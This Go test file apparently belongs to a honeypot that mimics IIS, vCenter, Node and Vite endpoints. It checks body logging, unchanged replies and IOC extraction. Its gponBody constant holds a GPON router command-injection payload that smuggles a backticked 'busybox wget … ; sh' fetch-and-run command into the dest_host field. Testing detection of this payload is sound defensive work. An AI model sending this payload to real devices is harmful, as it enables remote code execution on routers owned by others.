package core

import (
	"encoding/json"
	"io"
	"maps"
	"net"
	"net/http"
	"net/http/httptest"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
)

// gponBody is a GPON router bot's form (diag_Form's dest_host), its loader's host replaced with a
// documentation address.
const gponBody = "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox+wget+http://198.51.100.9/x.sh+-O+/tmp/x;sh+/tmp/x`&ipv=0"

const gponPath = "/GponForm/diag_Form?images/"

// A request no module handles keeps its body: the GPON loader posted to an unknown path on the web
// listener, on vCenter (and to vCenter's landing page) and on the Node and Vite engines gives the
// body fields and the loader's URL as an IOC, at stage 0. The reply is the one the same request
// without a body gets.
func TestUnmatchedBody(t *testing.T) {
	p, err := LoadPersona(personaWith(t, "vcenter-vmdir"))
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)

	// the net/http listeners: the web site ("") and vCenter's; each request its own client
	do := func(lis, method, uri, ip, body string, hdr ...string) *httptest.ResponseRecorder {
		var rd io.Reader
		if body != "" {
			rd = strings.NewReader(body)
		}
		req := httptest.NewRequest(method, uri, rd)
		req.RemoteAddr = ip + ":40000"
		req.Header.Set("User-Agent", "Hello, World "+ip)
		for i := 0; i+1 < len(hdr); i += 2 {
			req.Header.Set(hdr[i], hdr[i+1])
		}
		rec := httptest.NewRecorder()
		if lis == "" {
			s.ServeHTTP(rec, req)
		} else {
			s.Listener(lis).ServeHTTP(rec, req)
		}
		return rec
	}
	same := func(name string, got, want *httptest.ResponseRecorder) {
		hg, hw := got.Header().Clone(), want.Header().Clone()
		for _, h := range []http.Header{hg, hw} {
			h.Del("Date")
		}
		if got.Code != want.Code || got.Body.String() != want.Body.String() || !maps.EqualFunc(hg, hw, slices.Equal) {
			t.Errorf("%s: the body changed the reply: %d %v %q, without it %d %v %q", name, got.Code, hg, got.Body.String(), want.Code, hw, want.Body.String())
		}
	}
	web := do("", "POST", gponPath, "192.0.2.10", gponBody)
	if web.Code != 404 || web.Body.String() != string(s.P.notFound) {
		t.Fatalf("web: %d %q", web.Code, web.Body.String())
	}
	same("web", web, do("", "POST", gponPath, "192.0.2.20", ""))
	vc := do("vcenter", "POST", gponPath, "192.0.2.11", gponBody)
	if vc.Code != 404 || vc.Body.Len() != 0 {
		t.Fatalf("vcenter: %d %q", vc.Code, vc.Body.String())
	}
	same("vcenter", vc, do("vcenter", "POST", gponPath, "192.0.2.21", ""))
	landing := do("vcenter", "POST", "/", "192.0.2.12", gponBody)
	if landing.Code != 200 || !strings.Contains(landing.Body.String(), "ID_VC_Welcome") {
		t.Fatalf("vcenter POST /: %d", landing.Code)
	}
	same("vcenter POST /", landing, do("vcenter", "POST", "/", "192.0.2.22", ""))
	long := gponBody + "&pad=" + strings.Repeat("A", 9000)
	do("", "POST", gponPath, "192.0.2.13", long)
	do("", "POST", gponPath, "192.0.2.14", gponBody, "Expect", "100-continue")
	// percent-encoded host names, in the query and the body: an escape's hex digits are not part of them
	do("", "POST", "/GponForm/diag_Form?h=%24%28ping%20example.org%29", "192.0.2.15", "url=http%3A%2F%2Fexample.com%2Fx")

	// the raw engines, over TCP
	date := regexp.MustCompile(`(?m)^Date: .*\r\n`)
	raw := func(name, port string) (withBody, without string) {
		ln, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer ln.Close()
		go s.ServePlugin(name, ln)
		send := func(body string) string {
			c, err := net.Dial("tcp", ln.Addr().String())
			if err != nil {
				t.Fatal(err)
			}
			defer c.Close()
			c.SetDeadline(time.Now().Add(30 * time.Second))
			c.Write([]byte("POST " + gponPath + " HTTP/1.1\r\nHost: 127.0.0.1:" + port + "\r\nContent-Type: application/x-www-form-urlencoded\r\n" +
				"Connection: close\r\nContent-Length: " + strconv.Itoa(len(body)) + "\r\n\r\n" + body))
			b, _ := io.ReadAll(c)
			return date.ReplaceAllString(string(b), "")
		}
		return send(gponBody), send("")
	}
	for _, sv := range [][2]string{{"rules", "3000"}, {"vite", "5173"}} {
		got, want := raw(sv[0], sv[1])
		if !strings.HasPrefix(got, "HTTP/1.1 404 Not Found\r\n") || got != want {
			t.Errorf("%s: the body changed the reply: %q, without it %q", sv[0], got, want)
		}
	}

	// the body fields, on the request's event: request (the web site, vCenter), node, vite
	evs := map[string]map[string]any{}
	urlIOC := false
	for _, l := range strings.Split(log.String(), "\n") {
		var ev map[string]any
		if json.Unmarshal([]byte(l), &ev) != nil {
			continue
		}
		switch ev["event"] {
		case "request", "node", "vite":
			k := ev["event"].(string) + " " + ev["ip"].(string) + " " + ev["uri"].(string)
			if ev["stage"] != nil && ev["stage"] != 0.0 {
				t.Errorf("%s: stage %v", k, ev["stage"])
			}
			if _, seen := evs[k]; !seen { // the raw engines' first request carries the body
				evs[k] = ev
			}
		case "ioc":
			urlIOC = urlIOC || ev["kind"] == "url" && ev["value"] == "http://198.51.100.9/"
		}
	}
	// read is the bytes read: their SHA-256 is logged, and their first 2 KiB
	fields := func(k string, declared int, read string, cut bool) {
		ev := evs[k]
		if ev == nil {
			t.Errorf("%s: no event", k)
			return
		}
		bl, _ := ev["body_len"].(map[string]any)
		if bl["declared"] != float64(declared) || bl["read"] != float64(len(read)) || ev["body_sha256"] != Hash(read) ||
			ev["body_truncated"] != cut || ev["body"] != read[:min(len(read), unmatchedLog)] {
			t.Errorf("%s: body_len %v body_sha256 %v body_truncated %v body %.80q", k, ev["body_len"], ev["body_sha256"], ev["body_truncated"], ev["body"])
		}
	}
	n := len(gponBody)
	fields("request 192.0.2.10 "+gponPath, n, gponBody, false)
	fields("request 192.0.2.11 "+gponPath, n, gponBody, false)
	fields("request 192.0.2.12 /", n, gponBody, false)
	fields("node 127.0.0.1 "+gponPath, n, gponBody, false)
	fields("vite 127.0.0.1 "+gponPath, n, gponBody, false)
	fields("request 192.0.2.13 "+gponPath, len(long), long[:unmatchedRead], true) // 8 KiB read, 2 KiB logged
	fields("request 192.0.2.14 "+gponPath, n, "", true)                           // 100-continue: not read
	for _, k := range []string{"request 192.0.2.20 " + gponPath, "request 192.0.2.22 /"} {
		if ev := evs[k]; ev == nil || ev["body_len"] != nil {
			t.Errorf("%s: a request without a body has body fields: %v", k, ev)
		}
	}

	// the loader's URL and address are the IOCs of each service's adversary
	if !urlIOC {
		t.Error("no ioc event for http://198.51.100.9/")
	}
	c := s.T.IOC
	c.mu.Lock()
	var svcs []string
	if o := c.obs["url\x00http://198.51.100.9/"]; o != nil {
		svcs = slices.Clone(o.Services)
	}
	addr := c.obs["addr\x00198.51.100.9:80"] != nil
	hosts := c.obs["domain\x00example.com"] != nil && c.obs["domain\x00example.org"] != nil
	bogus := c.obs["domain\x002fexample.com"] != nil || c.obs["domain\x0020example.org"] != nil
	c.mu.Unlock()
	if !hosts || bogus {
		t.Errorf("percent-encoded host names: the domain IOCs example.com and example.org %v, a domain with an escape's hex digits %v", hosts, bogus)
	}
	for _, sv := range []string{"http", "vcenter", "rules", "vite"} {
		if !slices.Contains(svcs, sv) {
			t.Errorf("the URL IOC was not seen on %s: %q", sv, svcs)
		}
	}
	if !addr {
		t.Error("no addr IOC 198.51.100.9:80")
	}
}

// A body that stops short of its Content-Length, or a chunked one that never ends, on an unknown
// path still gets IIS's 404 (the reply the same request without a body gets) once the body's
// deadline ends, and the connection then closes: nothing waits for the rest of the body.
func TestUnmatchedShortBody(t *testing.T) {
	defer func(d time.Duration) { HTTPBodyTimeout = d }(HTTPBodyTimeout)
	HTTPBodyTimeout = 300 * time.Millisecond
	s := load(t)
	s.NoDelay = true
	srv := httptest.NewServer(BodyDeadline(s))
	defer srv.Close()
	date := regexp.MustCompile(`(?m)^Date: .*\r\n`)
	sendTo := func(srv *httptest.Server, req string) string {
		c, err := net.Dial("tcp", srv.Listener.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		defer c.Close()
		c.SetDeadline(time.Now().Add(5 * time.Second))
		io.WriteString(c, req)
		b, err := io.ReadAll(c)
		if err != nil {
			t.Errorf("%.60q: the connection did not close: %v, read %q", req, err, b)
		}
		return date.ReplaceAllString(string(b), "")
	}
	send := func(req string) string { return sendTo(srv, req) }
	want := send("POST /nope HTTP/1.1\r\nHost: example.com\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
	if !strings.HasPrefix(want, "HTTP/1.1 404 Not Found\r\n") || !strings.Contains(want, "Microsoft-IIS") {
		t.Fatalf("404 without a body: %q", want)
	}
	for _, req := range []string{
		"POST /nope HTTP/1.1\r\nHost: example.com\r\nContent-Length: 10\r\n\r\nabc",
		"POST /nope HTTP/1.1\r\nHost: example.com\r\nTransfer-Encoding: chunked\r\n\r\n3\r\nabc\r\n",
	} {
		if got := send(req); got != want {
			t.Errorf("%.60q: %q, want %q", req, got, want)
		}
	}
	// A responder that reads the body itself (the back-office login form, the tracking page's
	// search box) and gets a short one sends its own reply after the delay, not net/http's bare 200.
	held := load(t)
	srvHeld := httptest.NewServer(BodyDeadline(held))
	defer srvHeld.Close()
	for _, path := range []string{"/admin/", "/Track.aspx"} {
		got := sendTo(srvHeld, "POST "+path+" HTTP/1.1\r\nHost: example.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 10\r\n\r\nabc")
		head, body, _ := strings.Cut(got, "\r\n\r\n")
		if !strings.HasPrefix(head, "HTTP/1.1 200 OK\r\n") || !strings.Contains(head, "\r\nServer: Microsoft-IIS/") || body == "" {
			t.Errorf("%s with a short body: %q", path, got)
		}
	}
	// The same short body, then a closed half (CloseWrite): the reply is the responder's, in full,
	// after the delay.
	for _, path := range []string{"/admin/", "/Track.aspx"} {
		c, err := net.Dial("tcp", srvHeld.Listener.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		c.SetDeadline(time.Now().Add(5 * time.Second))
		t0 := time.Now()
		io.WriteString(c, "POST "+path+" HTTP/1.1\r\nHost: example.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 10\r\n\r\nabc")
		c.(*net.TCPConn).CloseWrite()
		b, _ := io.ReadAll(c)
		took := time.Since(t0)
		c.Close()
		head, body, _ := strings.Cut(string(b), "\r\n\r\n")
		if !strings.HasPrefix(head, "HTTP/1.1 200 OK\r\n") || !strings.Contains(head, "\r\nServer: Microsoft-IIS/") || body == "" || took < 500*time.Millisecond {
			t.Errorf("%s with a short body and a closed half, after %v: %q", path, took, b)
		}
	}
	// A short body, then a reset: the reply has nowhere to go, but the handler ends, with no panic.
	HTTPBodyTimeout = 5 * time.Second // the reset, not the deadline, ends the read
	fin := make(chan struct{}, 1)
	srvReset := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		BodyDeadline(held).ServeHTTP(w, r)
		fin <- struct{}{}
	}))
	defer srvReset.Close()
	c, err := net.Dial("tcp", srvReset.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	io.WriteString(c, "POST /admin/ HTTP/1.1\r\nHost: example.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 10\r\n\r\nabc")
	time.Sleep(200 * time.Millisecond) // the handler is reading the body
	c.(*net.TCPConn).SetLinger(0)
	c.Close()
	select {
	case <-fin:
	case <-time.After(15 * time.Second):
		t.Error("a short body and a reset: the handler did not end")
	}
}

// An unsized (chunked) body is read up to the buffer; one that fills it counts as cut, as what
// follows is not read. A body declared over 256 KiB is not read. A percent-encoded loader URL is
// scanned decoded too.
func TestUnmatchedUnsizedAndEncoded(t *testing.T) {
	for _, c := range []struct {
		n   int
		cut bool
	}{{100, false}, {unmatchedRead, true}, {9000, true}} {
		r := httptest.NewRequest("POST", "/x", nil)
		r.Body, r.ContentLength = io.NopCloser(strings.NewReader(strings.Repeat("a", c.n))), -1
		if b, cut := readUnmatched(r); len(b) != min(c.n, unmatchedRead) || cut != c.cut {
			t.Errorf("%d bytes unsized: read %d, cut %v", c.n, len(b), cut)
		}
	}
	if got := formText("dest_host=%60wget%20http%3A%2F%2F198.51.100.9%2Fx.sh%60&ipv=0"); !strings.Contains(got, "`wget http://198.51.100.9/x.sh`") {
		t.Errorf("formText: %q", got)
	}
	if got := formText(`{"jsonrpc":"2.0"}`); got != `{"jsonrpc":"2.0"}` {
		t.Errorf("formText changed text with no escapes: %q", got)
	}
	// a malformed escape stays; the good ones around it decode, and their hex digits are gone from the text as sent
	if got := formText("u=http%3A%2F%2Fexample.com%zz"); !strings.Contains(got, "http://example.com%zz") || strings.Contains(got, "2Fexample") {
		t.Errorf("formText with a malformed escape: %q", got)
	}
	// a body declared over unmatchedSkip is not read: net/http does not read it either
	r := httptest.NewRequest("POST", "/x", strings.NewReader("a"))
	r.ContentLength = unmatchedSkip + 1
	if b, cut := readUnmatched(r); len(b) != 0 || !cut {
		t.Errorf("a body declared over %d bytes: read %d, cut %v", unmatchedSkip, len(b), cut)
	}
}
